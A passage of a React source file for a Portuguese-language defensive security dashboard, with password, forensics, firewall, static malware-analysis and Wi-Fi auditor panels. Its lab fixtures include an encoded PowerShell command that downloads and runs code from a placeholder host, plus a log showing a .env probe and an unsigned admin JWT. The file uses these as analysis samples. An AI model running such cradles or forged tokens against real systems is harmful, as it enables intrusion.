                </label>
                <div className="grid grid-cols-2 gap-2">
                  <label className="flex items-center gap-1.5">
                    <input
                      type="checkbox"
                      checked={includeUpper}
                      onChange={(e) => setIncludeUpper(e.target.checked)}
                    />
                    Maiúsculas (A-Z)
                  </label>
                  <label className="flex items-center gap-1.5">
                    <input
                      type="checkbox"
                      checked={includeLower}
                      onChange={(e) => setIncludeLower(e.target.checked)}
                    />
                    Minúsculas (a-z)
                  </label>
                  <label className="flex items-center gap-1.5">
                    <input
                      type="checkbox"
                      checked={includeDigits}
                      onChange={(e) => setIncludeDigits(e.target.checked)}
                    />
                    Dígitos (0-9)
                  </label>
                  <label className="flex items-center gap-1.5">
                    <input
                      type="checkbox"
                      checked={includeSymbols}
                      onChange={(e) => setIncludeSymbols(e.target.checked)}
                    />
                    Símbolos (!@#$...)
                  </label>
                  <label className="flex items-center gap-1.5 col-span-2">
                    <input
                      type="checkbox"
                      checked={excludeAmbiguous}
                      onChange={(e) => setExcludeAmbiguous(e.target.checked)}
                    />
                    Excluir caracteres ambíguos (0, O, 1, l, I)
                  </label>
                </div>
              </div>
            ) : (
              <div className="space-y-2 text-xs">
                <label className="block">
                  Quantidade de palavras: <strong>{wordCount}</strong>
                  <input
                    type="range"
                    min={4}
                    max={10}
                    value={wordCount}
                    onChange={(e) => setWordCount(Number(e.target.value))}
                    className="w-full mt-1"
                  />
                </label>
              </div>
            )}

            <Button
              type="button"
              onClick={handleGenerate}
              disabled={loadingGen}
            >
              {loadingGen && <Loader2 className="h-4 w-4 mr-2 animate-spin" />}
              Gerar Credencial Segura
            </Button>

            {generatedResult && (
              <div className="p-3 rounded-md bg-slate-100 dark:bg-slate-900 border border-slate-300 dark:border-slate-700 space-y-2">
                <div className="font-mono text-sm break-all select-all">
                  {generatedResult.generated}
                </div>
                <div className="flex flex-wrap items-center justify-between gap-2 text-xs">
                  <div className="flex items-center gap-2">
                    <Badge variant="success">
                      {generatedResult.strength_label}
                    </Badge>
                    <span className="text-slate-400">
                      {generatedResult.entropy_bits} bits ·{" "}
                      {generatedResult.length} chars
                    </span>
                  </div>
                  <div className="flex gap-1.5">
                    <CopyTextButton value={generatedResult.generated} />
                    <Button
                      type="button"
                      size="sm"
                      variant="secondary"
                      onClick={() => {
                        setPasswordToAnalyze(generatedResult.generated);
                        void handleAnalyze(generatedResult.generated);
                      }}
                    >
                      Auditar esta senha
                    </Button>
                  </div>
                </div>
              </div>
            )}
          </div>

          {/* Analisador */}
          <div className="space-y-3 p-4 rounded-lg border border-slate-200 dark:border-slate-800">
            <h4 className="font-semibold text-sm">
              Analisador de Entropia &amp; Conformidade NIST/OWASP
            </h4>
            <div className="flex gap-2">
              <input
                type="password"
                aria-label="Senha para análise"
                placeholder="Digite ou cole uma senha para avaliar..."
                value={passwordToAnalyze}
                onChange={(e) => setPasswordToAnalyze(e.target.value)}
                className="flex-1 h-9 rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-3 text-xs"
              />
              <Button
                type="button"
                onClick={() => handleAnalyze()}
                disabled={loadingAna || !passwordToAnalyze}
              >
                {loadingAna && (
                  <Loader2 className="h-4 w-4 mr-2 animate-spin" />
                )}
                Analisar Senha
              </Button>
            </div>

            {analysisResult && (
              <div className="space-y-3 text-xs">
                <div className="flex items-center justify-between">
                  <div className="flex items-center gap-2">
                    <Badge
                      variant={
                        analysisResult.score >= 70
                          ? "success"
                          : analysisResult.score >= 45
                            ? "warning"
                            : "critical"
                      }
                    >
                      Score: {analysisResult.score}/100 (
                      {analysisResult.classification})
                    </Badge>
                  </div>
                  <span className="text-slate-400">
                    Entropia: {analysisResult.keyspace_entropy_bits} bits
                  </span>
                </div>

                <div className="grid grid-cols-2 gap-2 p-2.5 rounded bg-slate-100 dark:bg-slate-900/70">
                  <div>
                    <div className="text-slate-400">Argon2id/bcrypt (Lento)</div>
                    <div className="font-semibold">
                      {analysisResult.crack_time_offline_slow}
                    </div>
                  </div>
                  <div>
                    <div className="text-slate-400">GPU SHA-256 (Rápido)</div>
                    <div className="font-semibold">
                      {analysisResult.crack_time_offline_fast}
                    </div>
                  </div>
                </div>

                {analysisResult.detected_patterns.length > 0 && (
                  <div className="space-y-1">
                    <div className="font-semibold text-amber-400">
                      Fragilidades detectadas:
                    </div>
                    <ul className="list-disc pl-4 space-y-0.5 text-amber-300">
                      {analysisResult.detected_patterns.map((p) => (
                        <li key={p}>{p}</li>
                      ))}
                    </ul>
                  </div>
                )}

                <div className="space-y-1">
                  {analysisResult.compliance_checks.map((c) => (
                    <div
                      key={c.standard}
                      className="flex items-start gap-2 p-2 rounded border border-slate-200 dark:border-slate-800"
                    >
                      {c.passed ? (
                        <CheckCircle2 className="h-4 w-4 text-emerald-400 shrink-0" />
                      ) : (
                        <AlertTriangle className="h-4 w-4 text-red-400 shrink-0" />
                      )}
                      <div>
                        <div className="font-semibold">{c.standard}</div>
                        <div className="text-slate-400">{c.detail}</div>
                      </div>
                    </div>
                  ))}
                </div>
              </div>
            )}
          </div>
        </div>
      </CardContent>
    </Card>
  );
}

// ---------------------------------------------------------------------------
// 3. Forensics
// ---------------------------------------------------------------------------

const SAMPLE_FORENSICS_LOG = `2026-11-20T18:10:02Z WARN auth-gw client=198.51.100.77 path="/api/v1/login" status="401" ref="https://c2-lab.example.invalid/stage1?token=secret123"
2026-11-20T18:10:05Z ERROR proxy src=10.20.0.14 dst=198.51.100.77 "GET /admin/.env HTTP/1.1" 404 512
2026-11-20T18:10:09Z INFO validator CVE-2024-3094 sha256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
jwt_observed=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJsYWItdXNlciIsInJvbGUiOiJhZG1pbiIsImV4cCI6MTcwMDAwMDAwMH0.`;

function ForensicsWorkspace({ token }: { token: string | null }) {
  const [artifactName, setArtifactName] = useState("incidente-lab.log");
  const [content, setContent] = useState("");
  const [defang, setDefang] = useState(true);
  const [result, setResult] = useState<ForensicsAnalyzeResponse | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  async function handleAnalyze() {
    if (!content.trim()) return;
    setLoading(true);
    setError(null);
    try {
      const res = await analyzeForensicsTool(
        { content, artifact_name: artifactName, defang_iocs: defang },
        token
      );
      setResult(res);
    } catch (err) {
      setError(
        err instanceof Error ? err.message : "Erro na análise forense."
      );
    } finally {
      setLoading(false);
    }
  }

  return (
    <Card>
      <CardHeader>
        <div className="flex flex-wrap items-center justify-between gap-2">
          <div>
            <CardTitle className="flex items-center gap-2 text-base">
              <Fingerprint className="h-5 w-5 text-pink-400" />
              Forensics · Extração de IOCs, Hashes, Timeline e JWT
            </CardTitle>
            <p className="text-xs text-slate-500 dark:text-slate-400 mt-1">
              Calcula hashes criptográficos, extrai e realiza defang seguro de
              IOCs, reconstrói timeline de logs e detecta vazamento de
              credenciais.
            </p>
          </div>
          <Button
            type="button"
            size="sm"
            variant="outline"
            onClick={() => setContent(SAMPLE_FORENSICS_LOG)}
          >
            Carregar Exemplo de Laboratório
          </Button>
        </div>
      </CardHeader>
      <CardContent className="space-y-4">
        <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
          <div className="md:col-span-2">
            <label
              htmlFor="forensics-name"
              className="block text-xs font-medium mb-1"
            >
              Nome do Artefato
            </label>
            <input
              id="forensics-name"
              type="text"
              value={artifactName}
              onChange={(e) => setArtifactName(e.target.value)}
              className="w-full h-9 rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-3 text-xs"
            />
          </div>
          <label className="flex items-center gap-2 text-xs pt-5">
            <input
              type="checkbox"
              checked={defang}
              onChange={(e) => setDefang(e.target.checked)}
            />
            Aplicar Defang em URLs, Domínios e IPs (`hxxp`, `[.]`)
          </label>
        </div>

        <textarea
          rows={6}
          aria-label="Conteúdo do artefato forense"
          placeholder="Cole logs de servidor, cabeçalhos HTTP, tokens JWT ou trechos suspeitos..."
          value={content}
          onChange={(e) => setContent(e.target.value)}
          className="w-full rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 p-3 font-mono text-xs"
        />

        <Button
          type="button"
          onClick={handleAnalyze}
          disabled={loading || !content.trim()}
        >
          {loading && <Loader2 className="h-4 w-4 mr-2 animate-spin" />}
          Executar Análise Forense
        </Button>

        {error && (
          <div
            role="alert"
            className="p-3 rounded-md border border-red-500/40 bg-red-500/10 text-xs text-red-400"
          >
            {error}
          </div>
        )}

        {result && (
          <div className="space-y-4 pt-3 border-t border-slate-200 dark:border-slate-800 text-xs">
            <p className="font-medium text-slate-200">{result.summary}</p>

            {result.secret_leak_warnings.length > 0 && (
              <div className="p-3 rounded-md border border-red-500/40 bg-red-500/10 text-red-300 space-y-1">
                <div className="font-semibold">
                  Alertas de Exposição de Credenciais:
                </div>
                {result.secret_leak_warnings.map((w) => (
                  <div key={w}>• {w}</div>
                ))}
              </div>
            )}

            <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
              <div className="p-3 rounded-md border border-slate-200 dark:border-slate-800 space-y-1 font-mono text-[11px]">
                <div className="font-sans font-semibold text-xs mb-1">
                  Integridade &amp; Entropia ({result.shannon_entropy} bits/byte)
                </div>
                <div className="truncate">MD5: {result.hashes.md5}</div>
                <div className="truncate">SHA1: {result.hashes.sha1}</div>
                <div className="truncate">SHA256: {result.hashes.sha256}</div>
              </div>

              <div className="p-3 rounded-md border border-slate-200 dark:border-slate-800 space-y-1">
                <div className="font-semibold">Linha do Tempo</div>
                <div>Eventos com timestamp: {result.timeline.events_detected}</div>
                <div>Início: {result.timeline.first_timestamp ?? "—"}</div>
                <div>Fim: {result.timeline.last_timestamp ?? "—"}</div>
              </div>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
              <div className="p-3 rounded border border-slate-200 dark:border-slate-800">
                <div className="font-semibold mb-1">
                  IPv4 Públicos ({result.iocs.ipv4_public.length})
                </div>
                <div className="flex flex-wrap gap-1">
                  {result.iocs.ipv4_public.map((ip) => (
                    <Badge key={ip} variant="warning">
                      {ip}
                    </Badge>
                  ))}
                  {result.iocs.ipv4_public.length === 0 && (
                    <span className="text-slate-400">Nenhum</span>
                  )}
                </div>
              </div>
              <div className="p-3 rounded border border-slate-200 dark:border-slate-800">
                <div className="font-semibold mb-1">
                  URLs &amp; Domínios ({result.iocs.urls.length + result.iocs.domains.length})
                </div>
                <div className="flex flex-wrap gap-1">
                  {[...result.iocs.urls, ...result.iocs.domains]
                    .slice(0, 12)
                    .map((u) => (
                      <Badge key={u} variant="outline">
                        {u}
                      </Badge>
                    ))}
                </div>
              </div>
              <div className="p-3 rounded border border-slate-200 dark:border-slate-800">
                <div className="font-semibold mb-1">
                  CVEs &amp; Hashes ({result.iocs.cves.length + result.iocs.hashes.length})
                </div>
                <div className="flex flex-wrap gap-1">
                  {result.iocs.cves.map((c) => (
                    <Badge key={c} variant="critical">
                      {c}
                    </Badge>
                  ))}
                  {result.iocs.hashes.slice(0, 4).map((h) => (
                    <Badge key={h} variant="secondary">
                      {h.slice(0, 14)}...
                    </Badge>
                  ))}
                </div>
              </div>
            </div>

            {result.jwt_inspection.detected && (
              <div className="p-3 rounded-md border border-amber-500/40 bg-amber-500/5 space-y-1.5">
                <div className="font-semibold">Inspeção Passiva de JWT</div>
                {result.jwt_inspection.warnings.map((w) => (
                  <div key={w} className="text-amber-300">
                    • {w}
                  </div>
                ))}
                <pre className="p-2 rounded bg-slate-950 text-[11px] overflow-x-auto">
                  {JSON.stringify(
                    {
                      header: result.jwt_inspection.header,
                      payload_sanitized: result.jwt_inspection.payload_sanitized,
                    },
                    null,
                    2
                  )}
                </pre>
              </div>
            )}
          </div>
        )}
      </CardContent>
    </Card>
  );
}

// ---------------------------------------------------------------------------
// 4. Firewall Tester
// ---------------------------------------------------------------------------

const SAMPLE_FIREWALL_RULES = `# Política de perímetro de laboratório
iptables -A INPUT -p tcp -s 0.0.0.0/0 --dport 443 -j ACCEPT
iptables -A INPUT -p tcp -s 0.0.0.0/0 --dport 5432 -j ACCEPT
iptables -A INPUT -p tcp -s 10.0.0.0/8 --dport 22 -j ACCEPT
iptables -A INPUT -p tcp -s 10.20.0.0/16 --dport 22 -j DENY`;

function FirewallTesterWorkspace({ token }: { token: string | null }) {
  const [rulesText, setRulesText] = useState("");
  const [simEnabled, setSimEnabled] = useState(true);
  const [proto, setProto] = useState<"TCP" | "UDP" | "ICMP">("TCP");
  const [srcIp, setSrcIp] = useState("10.20.1.15");
  const [dstPort, setDstPort] = useState(22);
  const [result, setResult] = useState<FirewallAnalyzeResponse | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  async function handleTest() {
    if (!rulesText.trim()) return;
    setLoading(true);
    setError(null);
    try {
      const res = await analyzeFirewallTool(
        {
          rules_text: rulesText,
          test_packet: simEnabled
            ? {
                protocol: proto,
                source_ip: srcIp,
                destination_port: dstPort,
              }
            : null,
        },
        token
      );
      setResult(res);
    } catch (err) {
      setError(
        err instanceof Error ? err.message : "Erro ao testar regras de firewall."
      );
    } finally {
      setLoading(false);
    }
  }

  return (
    <Card>
      <CardHeader>
        <div className="flex flex-wrap items-center justify-between gap-2">
          <div>
            <CardTitle className="flex items-center gap-2 text-base">
              <ShieldAlert className="h-5 w-5 text-yellow-400" />
              Firewall Tester · Auditoria de Políticas &amp; Simulador de Pacotes
            </CardTitle>
            <p className="text-xs text-slate-500 dark:text-slate-400 mt-1">
              Analisa regras `iptables`, `ufw` ou listas genéricas (`ALLOW/DENY`)
              quanto a portas críticas expostas, regras sombreadas e ausência de
              Default-Deny.
            </p>
          </div>
          <Button
            type="button"
            size="sm"
            variant="outline"
            onClick={() => setRulesText(SAMPLE_FIREWALL_RULES)}
          >
            Carregar Regras de Laboratório
          </Button>
        </div>
      </CardHeader>
      <CardContent className="space-y-4">
        <textarea
          rows={6}
          aria-label="Regras de firewall"
          placeholder="Cole regras iptables, ufw ou ALLOW/DENY PROTO SRC PORT..."
          value={rulesText}
          onChange={(e) => setRulesText(e.target.value)}
          className="w-full rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 p-3 font-mono text-xs"
        />

        <div className="p-3 rounded-md border border-slate-200 dark:border-slate-800 space-y-2">
          <label className="flex items-center gap-2 text-xs font-medium">
            <input
              type="checkbox"
              checked={simEnabled}
              onChange={(e) => setSimEnabled(e.target.checked)}
            />
            Simular correspondência de pacote nas regras ordenadas
          </label>
          {simEnabled && (
            <div className="grid grid-cols-1 md:grid-cols-3 gap-2 text-xs">
              <select
                aria-label="Protocolo do pacote"
                value={proto}
                onChange={(e) =>
                  setProto(e.target.value as "TCP" | "UDP" | "ICMP")
                }
                className="h-8 rounded border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2"
              >
                <option value="TCP">TCP</option>
                <option value="UDP">UDP</option>
                <option value="ICMP">ICMP</option>
              </select>
              <input
                type="text"
                aria-label="IP de origem do pacote"
                value={srcIp}
                onChange={(e) => setSrcIp(e.target.value)}
                placeholder="IP de origem (ex.: 198.51.100.10)"
                className="h-8 rounded border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2"
              />
              <input
                type="number"
                aria-label="Porta de destino"
                min={1}
                max={65535}
                value={dstPort}
                onChange={(e) => setDstPort(Number(e.target.value))}
                className="h-8 rounded border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2"
              />
            </div>
          )}
        </div>

        <Button
          type="button"
          onClick={handleTest}
          disabled={loading || !rulesText.trim()}
        >
          {loading && <Loader2 className="h-4 w-4 mr-2 animate-spin" />}
          Auditar Regras de Firewall
        </Button>

        {error && (
          <div
            role="alert"
            className="p-3 rounded-md border border-red-500/40 bg-red-500/10 text-xs text-red-400"
          >
            {error}
          </div>
        )}

        {result && (
          <div className="space-y-3 pt-3 border-t border-slate-200 dark:border-slate-800 text-xs">
            <div className="flex flex-wrap items-center gap-2">
              <Badge
                variant={
                  result.posture_score >= 80
                    ? "success"
                    : result.posture_score >= 50
                      ? "warning"
                      : "critical"
                }
              >
                Postura: {result.posture_score}/100
              </Badge>
              <Badge variant="outline">
                Regras interpretadas: {result.total_rules_parsed}
              </Badge>
              <Badge variant={result.has_default_deny ? "success" : "critical"}>
                Default-Deny: {result.has_default_deny ? "Sim" : "Ausente"}
              </Badge>
            </div>

            {result.simulation && (
              <div className="p-3 rounded-md border border-sky-500/40 bg-sky-500/10 space-y-1">
                <div className="font-semibold">
                  Resultado da Simulação: {result.simulation.verdict}
                </div>
                <div>{result.simulation.explanation}</div>
              </div>
            )}

            <div className="space-y-2">
              {result.findings.map((f, idx) => (
                <div
                  key={`${f.title}-${idx}`}
                  className="p-3 rounded-md border border-slate-200 dark:border-slate-800 space-y-1"
                >
                  <div className="flex items-center gap-2">
                    <Badge variant={severityBadgeVariant(f.severity)}>
                      {f.severity}
                    </Badge>
                    <Badge variant="outline">{f.cwe_id}</Badge>
                    <span className="font-semibold">{f.title}</span>
                  </div>
                  <p className="text-slate-400">{f.description}</p>
                  <p className="text-emerald-400">
                    <strong>Correção:</strong> {f.remediation}
                  </p>
                </div>
              ))}
            </div>
          </div>
        )}
      </CardContent>
    </Card>
  );
}

// ---------------------------------------------------------------------------
// 5. Malware Analysis
// ---------------------------------------------------------------------------

const SAMPLE_MALWARE_PAYLOAD =
  "powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AbABhAGIALQBtAGEAbAB3AGEAcgBlAC0AcwBhAG0AcABsAGUALgBpAG4AdgBhAGwAaQBkAC8AcwB0AGEAZwBlACcAKQA=";

function MalwareAnalysisWorkspace({ token }: { token: string | null }) {
  const [filename, setFilename] = useState("amostra-lab.ps1");
  const [encoding, setEncoding] = useState<"TEXT" | "BASE64" | "HEX">("TEXT");
  const [payload, setPayload] = useState("");
  const [result, setResult] = useState<MalwareAnalyzeResponse | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  async function handleAnalyze() {
    if (!payload.trim()) return;
    setLoading(true);
    setError(null);
    try {
      const res = await analyzeMalwareTool(
        { payload, filename, input_encoding: encoding },
        token
      );
      setResult(res);
    } catch (err) {
      setError(
        err instanceof Error ? err.message : "Erro na análise estática."
      );
    } finally {
      setLoading(false);
    }
  }

  return (
    <Card>
      <CardHeader>
        <div className="flex flex-wrap items-center justify-between gap-2">
          <div>
            <CardTitle className="flex items-center gap-2 text-base">
              <Skull className="h-5 w-5 text-rose-400" />
              Malware Analysis · Inspeção Estática &amp; MITRE ATT&amp;CK
            </CardTitle>
            <p className="text-xs text-slate-500 dark:text-slate-400 mt-1">
              Decodifica payloads Base64/Hex e comandos PowerShell ofuscados
              estaticamente (sem qualquer execução), calcula entropia e identifica
              assinaturas suspeitas.
            </p>
          </div>
          <Button
            type="button"
            size="sm"
            variant="outline"
            onClick={() => setPayload(SAMPLE_MALWARE_PAYLOAD)}
          >
            Carregar Payload Inofensivo de Laboratório
          </Button>
        </div>
      </CardHeader>
      <CardContent className="space-y-4">
        <div className="grid grid-cols-1 md:grid-cols-3 gap-3 text-xs">
          <div className="md:col-span-2">
            <label className="block font-medium mb-1">Nome da Amostra</label>
            <input
              type="text"
              value={filename}
              onChange={(e) => setFilename(e.target.value)}
              className="w-full h-9 rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-3"
            />
          </div>
          <div>
            <label className="block font-medium mb-1">Codificação de Entrada</label>
            <select
              value={encoding}
              onChange={(e) =>
                setEncoding(e.target.value as "TEXT" | "BASE64" | "HEX")
              }
              className="w-full h-9 rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2.5"
            >
              <option value="TEXT">TEXT (Script / Texto)</option>
              <option value="BASE64">BASE64</option>
              <option value="HEX">HEX</option>
            </select>
          </div>
        </div>

        <textarea
          rows={5}
          aria-label="Payload para análise estática"
          placeholder="Cole script suspeito, string codificada em Base64 ou dump hexadecimal..."
          value={payload}
          onChange={(e) => setPayload(e.target.value)}
          className="w-full rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 p-3 font-mono text-xs"
        />

        <Button
          type="button"
          onClick={handleAnalyze}
          disabled={loading || !payload.trim()}
        >
          {loading && <Loader2 className="h-4 w-4 mr-2 animate-spin" />}
          Analisar Estaticamente
        </Button>

        {error && (
          <div
            role="alert"
            className="p-3 rounded-md border border-red-500/40 bg-red-500/10 text-xs text-red-400"
          >
            {error}
          </div>
        )}

        {result && (
          <div className="space-y-3 pt-3 border-t border-slate-200 dark:border-slate-800 text-xs">
            <div className="flex flex-wrap items-center gap-2">
              <Badge
                variant={
                  result.verdict === "HIGH_RISK_MALICIOUS_INDICATORS"
                    ? "critical"
                    : result.verdict === "SUSPICIOUS"
                      ? "warning"
                      : "success"
                }
              >
                {result.verdict} (Risco {result.risk_score}/100)
              </Badge>
              <Badge variant="outline">{result.file_type_guess}</Badge>
              <Badge variant={result.high_entropy_warning ? "warning" : "outline"}>
                Entropia: {result.shannon_entropy}
              </Badge>
            </div>

            {result.deobfuscated_previews.length > 0 && (
              <div className="p-3 rounded-md border border-amber-500/40 bg-amber-500/5 space-y-1.5">
                <div className="font-semibold">
                  Conteúdo Desofuscado (Prévia Segura):
                </div>
                {result.deobfuscated_previews.map((item, idx) => (
                  <div key={idx} className="space-y-0.5">
                    <div className="text-[11px] text-amber-300">
                      {item.encoding}
                    </div>
                    <pre className="p-2 rounded bg-slate-950 font-mono text-[11px] overflow-x-auto">
                      {item.decoded_preview}
                    </pre>
                  </div>
                ))}
              </div>
            )}

            {result.signature_hits.length > 0 && (
              <div className="space-y-2">
                <div className="font-semibold">
                  Assinaturas &amp; Heurísticas Acionadas (
                  {result.signature_hits.length})
                </div>
                {result.signature_hits.map((hit) => (
                  <div
                    key={hit.rule_id}
                    className="p-3 rounded border border-slate-200 dark:border-slate-800 space-y-1"
                  >
                    <div className="flex items-center gap-2">
                      <Badge variant={severityBadgeVariant(hit.severity)}>
                        {hit.severity}
                      </Badge>
                      <Badge variant="outline">MITRE {hit.mitre_attack}</Badge>
                      <span className="font-semibold">
                        [{hit.rule_id}] {hit.name}
                      </span>
                    </div>
                    <p className="text-slate-400">{hit.description}</p>
                    <div className="font-mono text-[11px] bg-slate-950 p-1.5 rounded">
                      {hit.matched_excerpt}
                    </div>
                  </div>
                ))}
              </div>
            )}

            <div className="p-3 rounded border border-slate-200 dark:border-slate-800 space-y-1">
              <div className="font-semibold">Recomendações de Contenção</div>
              <ul className="list-disc pl-4 space-y-0.5 text-slate-300">
                {result.containment_recommendations.map((r) => (
                  <li key={r}>{r}</li>
                ))}
              </ul>
            </div>
          </div>
        )}
      </CardContent>
    </Card>
  );
}

// ---------------------------------------------------------------------------
// 6. WiFi Auditor
// ---------------------------------------------------------------------------

const SAMPLE_NETSH_WIFI = `SSID 1 : Corp-Lab-Secure
    Tipo de rede           : Infraestrutura
    Autenticação            : WPA3-Personal
    Criptografia            : CCMP
    BSSID 1                 : 02:11:22:33:44:55
         Sinal              : 88%
         Canal              : 6
SSID 2 : Corp-Lab-Secure
    Tipo de rede           : Infraestrutura
    Autenticação            : Aberta
    Criptografia            : Nenhuma
    BSSID 1                 : 02:99:88:77:66:55
         Sinal              : 92%
         Canal              : 3
SSID 3 : TP-Link_Legado
    Tipo de rede           : Infraestrutura
    Autenticação            : WEP
    Criptografia            : WEP
    BSSID 1                 : 02:aa:bb:cc:dd:ee
         Sinal              : 65%
         Canal              : 11`;

function WifiAuditorWorkspace({ token }: { token: string | null }) {
  const [rawScanOutput, setRawScanOutput] = useState("");
  const [connectedIfaceOutput, setConnectedIfaceOutput] = useState("");
  const [extraSsid, setExtraSsid] = useState("");
  const [extraAuth, setExtraAuth] = useState("WPA2-Personal");
  const [extraWps, setExtraWps] = useState(false);
  const [result, setResult] = useState<WifiAnalyzeResponse | null>(null);
  const [scanSource, setScanSource] = useState<string | null>(null);
  const [capturedAt, setCapturedAt] = useState<string | null>(null);
  const [sensorHint, setSensorHint] = useState<string | null>(null);
  const [autoRefresh, setAutoRefresh] = useState(false);
  const [scanningLive, setScanningLive] = useState(false);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  const handleLiveScan = useCallback(async () => {
    setScanningLive(true);
    setError(null);
    setSensorHint(null);
    try {
      const hostRes = await scanLocalWifiTool(token);
      if (hostRes.available && hostRes.audit) {
        setRawScanOutput(hostRes.raw_scan_output ?? "");
        setConnectedIfaceOutput(hostRes.connected_interface_output ?? "");
        setResult(hostRes.audit);
        setScanSource(`Captura Real · Host (${hostRes.source})`);
        setCapturedAt(hostRes.captured_at ?? null);
        return;
      }

      const bridgeRes = await fetchHostWifiBridgeScan();
      if (bridgeRes.available && bridgeRes.raw_scan_output) {
        setRawScanOutput(bridgeRes.raw_scan_output);
        setConnectedIfaceOutput(bridgeRes.connected_interface_output ?? "");
        const audited = await analyzeWifiTool(
          {
            raw_scan_output: bridgeRes.raw_scan_output,
            connected_interface_output:
              bridgeRes.connected_interface_output ?? null,
            networks: [],
          },
          token
        );
        setResult(audited);
        setScanSource(
          `Captura Real · Sensor Local 127.0.0.1:8765 (${bridgeRes.tool ?? "netsh"})`
        );
        setCapturedAt(bridgeRes.captured_at ?? null);
        return;
      }

      setAutoRefresh(false);
      setSensorHint(
        bridgeRes.error ||
          hostRes.detail ||
          "Sensor local Wi-Fi não encontrado em 127.0.0.1:8765."
      );
    } catch (err) {
      setError(
        err instanceof Error
          ? err.message
          : "Falha ao escanear redes Wi-Fi reais."
      );
    } finally {
      setScanningLive(false);
    }
  }, [token]);

  useEffect(() => {
    if (!autoRefresh) return;
    const timer = setInterval(() => {
      void handleLiveScan();
    }, 15000);
    return () => clearInterval(timer);
  }, [autoRefresh, handleLiveScan]);

  async function handleAudit() {
    const networks: WifiNetworkInput[] = extraSsid.trim()
      ? [
          {
            ssid: extraSsid.trim(),
            authentication: extraAuth,
            encryption: extraAuth === "Open" ? "None" : "CCMP",
            wps_enabled: extraWps,
          },
        ]
      : [];

    if (!rawScanOutput.trim() && networks.length === 0) return;

    setLoading(true);
    setError(null);
    try {
      const res = await analyzeWifiTool(
        {
          raw_scan_output: rawScanOutput.trim() || null,
          connected_interface_output: connectedIfaceOutput.trim() || null,
          networks,
        },
        token
      );
      setResult(res);
      setScanSource("Auditoria Manual / Entrada Fornecida");
    } catch (err) {
      setError(
        err instanceof Error ? err.message : "Erro na auditoria Wi-Fi."
      );
    } finally {
      setLoading(false);
    }
  }

  return (
    <Card>
      <CardHeader>
        <div className="flex flex-wrap items-center justify-between gap-2">
          <div>
            <CardTitle className="flex items-center gap-2 text-base">
              <Wifi className="h-5 w-5 text-sky-400" />
              WiFi Auditor · Auditoria Passiva Real de Redes Sem Fio
            </CardTitle>
            <p className="text-xs text-slate-500 dark:text-slate-400 mt-1">
              Lê passivamente o adaptador Wi-Fi real via `netsh` (Windows) ou
              `nmcli` (Linux) — identificando redes abertas/WEP/TKIP, canais
              sobrepostos, bandas e indícios de Evil Twin.
            </p>
          </div>
          <div className="flex flex-wrap items-center gap-2">
            <Button
              type="button"
              size="sm"
              onClick={() => void handleLiveScan()}
              disabled={scanningLive}
            >
              {scanningLive ? (
                <Loader2 className="h-3.5 w-3.5 mr-1.5 animate-spin" />
              ) : (
                <RefreshCw className="h-3.5 w-3.5 mr-1.5" />
              )}
              Escanear Wi-Fi Real Agora
            </Button>
            <Button
              type="button"
              size="sm"
              variant="outline"
              onClick={() => {
                setConnectedIfaceOutput("");
                setRawScanOutput(SAMPLE_NETSH_WIFI);
                setScanSource(null);
              }}
            >
              Carregar Exemplo de Laboratório
            </Button>
          </div>
        </div>
      </CardHeader>
      <CardContent className="space-y-4">
        <div className="flex flex-wrap items-center justify-between gap-2 text-xs">
          <label className="flex items-center gap-2 cursor-pointer">
            <input
              type="checkbox"
              checked={autoRefresh}
              onChange={(e) => setAutoRefresh(e.target.checked)}
            />
            Auto-atualizar varredura real a cada 15s
          </label>
          {scanSource && (
            <div className="flex flex-wrap items-center gap-2">
              <Badge variant="success">{scanSource}</Badge>
              {capturedAt && (
                <span className="text-slate-400">
                  {new Date(capturedAt).toLocaleTimeString("pt-BR")}
                </span>
              )}
            </div>
          )}
        </div>

        {sensorHint && (
          <div className="p-3 rounded-md border border-amber-500/40 bg-amber-500/10 text-xs space-y-2">
            <div className="font-semibold text-amber-300">
              Para leitura direta da placa Wi-Fi do Windows a partir do Docker:
            </div>
            <p className="text-slate-300">
              Execute o sensor passivo em loopback no host (sem privilégios
              especiais) e clique novamente em{" "}
              <strong>Escanear Wi-Fi Real Agora</strong>. Motivo atual:{" "}
              {sensorHint}
            </p>
            <div className="flex flex-wrap items-center justify-between gap-2 p-2 rounded bg-slate-950 font-mono text-[11px]">
              <span>python scripts/wifi_local_sensor.py</span>
              <CopyTextButton value="python scripts/wifi_local_sensor.py" />
            </div>
          </div>
        )}

        <textarea
          rows={6}
          aria-label="Saída de varredura Wi-Fi"
          placeholder="Clique em 'Escanear Wi-Fi Real Agora' ou cole a saída de `netsh wlan show networks mode=bssid` / `nmcli`..."
          value={rawScanOutput}
          onChange={(e) => setRawScanOutput(e.target.value)}
          className="w-full rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 p-3 font-mono text-xs"
        />

